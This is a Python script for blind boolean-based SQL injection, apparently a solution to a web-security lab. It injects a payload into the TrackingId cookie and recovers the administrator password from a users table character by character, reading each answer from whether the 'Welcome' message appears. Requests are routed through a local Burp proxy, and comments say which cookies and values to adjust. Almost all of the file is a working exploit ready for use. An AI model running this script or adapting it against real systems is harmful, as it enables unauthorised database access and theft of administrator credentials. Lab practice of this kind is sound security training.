import sys#need to install requests module if you don't have it
import requests#need to install requests module if you don't have it
import urllib3#need to install requests module if you don't have it
import urllib

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}#need to change the proxy if you are not using burp suite

def sqli_password(url):
    password_extracted = ""
    for i in range(1,21):#need to change the range according to the length of the password but add some extra length to be sure
        for j in range(32,126):
            sqli_payload = "' and (select ascii(substring(password,%s,1)) from users where username='administrator')='%s'--" % (i,j)#ok here you will need to change substring() to substr()for oracle also adjust the accordingly
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookies = {'TrackingId': 'dCqiyv8E4BfhhpHL' + sqli_payload_encoded, 'session': 'bdb4dZfXEcfucciq98jCIYBJW4NL7y7M'}#need to change the trackingid and sessionid
            r = requests.get(url, cookies=cookies, verify=False, proxies=proxies)
            if "Welcome" not in r.text:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
            else:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break

def main():
    if len(sys.argv) != 2:
        print("(+) Usage: %s <url>" % sys.argv[0])#need to change the example url to something relevant
        print("(+) Example: %s www.example.com" % sys.argv[0])#need to change the example url to something relevant

    url = sys.argv[1]
    print("(+) Retrieving administrator password...")
    sqli_password(url)

if __name__ == "__main__":
    main()